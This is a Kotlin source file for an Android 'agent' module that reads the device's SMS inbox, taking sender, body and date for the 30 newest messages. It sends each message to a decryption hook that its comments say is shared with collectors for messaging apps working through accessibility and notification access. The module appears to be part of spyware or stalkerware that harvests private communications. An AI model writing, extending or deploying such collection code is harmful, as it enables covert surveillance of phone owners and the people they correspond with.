package com.myapp.agent.collectors

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.net.Uri
import android.util.Log
import androidx.core.content.ContextCompat
import com.myapp.agent.DecryptionBoundaryHook

/**
 * SMS collector: content-provider drain + accessibility/notification boundary.
 * Provider rows are pushed into [DecryptionBoundaryHook] so the shared bridge
 * writes artifacts uniformly with messaging apps.
 */
class SessionCollectorSMS : Collector {
    override val source: String = "sms"

    override suspend fun drainAndForward(context: Context) {
        DecryptionBoundaryHookBridge.dispatchIfAny(source, context)
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_SMS)
            != PackageManager.PERMISSION_GRANTED
        ) {
            Log.d(TAG, "READ_SMS not granted; skip provider drain")
            return
        }
        val uri = Uri.parse("content://sms/inbox")
        val cursor = runCatching {
            context.contentResolver.query(
                uri,
                arrayOf("_id", "address", "body", "date"),
                null, null, "date DESC LIMIT 30",
            )
        }.getOrNull() ?: return
        cursor.use { c ->
            val idxAddr = c.getColumnIndex("address")
            val idxBody = c.getColumnIndex("body")
            val idxDate = c.getColumnIndex("date")
            while (c.moveToNext()) {
                val addr = if (idxAddr >= 0) c.getString(idxAddr).orEmpty() else ""
                val body = if (idxBody >= 0) c.getString(idxBody).orEmpty() else ""
                if (body.isBlank()) continue
                val date = if (idxDate >= 0) c.getLong(idxDate) else 0L
                val payload = "from=$addr\ndate=$date\n$body"
                DecryptionBoundaryHook.dispatch(source, payload.toByteArray(Charsets.UTF_8))
            }
        }
        // Second drain after provider injection
        DecryptionBoundaryHookBridge.dispatchIfAny(source, context)
    }

    companion object {
        private const val TAG = "SessionCollectorSMS"
    }
}
